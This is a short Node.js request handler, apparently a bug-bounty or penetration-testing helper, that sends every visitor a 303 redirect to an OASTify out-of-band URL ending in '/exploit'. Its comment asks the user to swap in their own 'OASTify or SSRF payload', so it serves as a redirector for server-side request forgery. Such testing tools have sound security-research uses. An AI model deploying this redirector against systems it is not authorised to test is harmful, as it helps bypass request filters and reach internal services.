module.exports = (req, res) => {
  // The destination URL for the redirect
  // CHANGE THIS URL to your OASTify or SSRF payload!
  const destinationUrl = 'https://dwdp06fst21pqty7316p768e65c00qof.oastify.com/exploit';

  // Set the 303 status code
  res.writeHead(303, {
    'Location': destinationUrl
  });

  // End the response
  res.end();
};
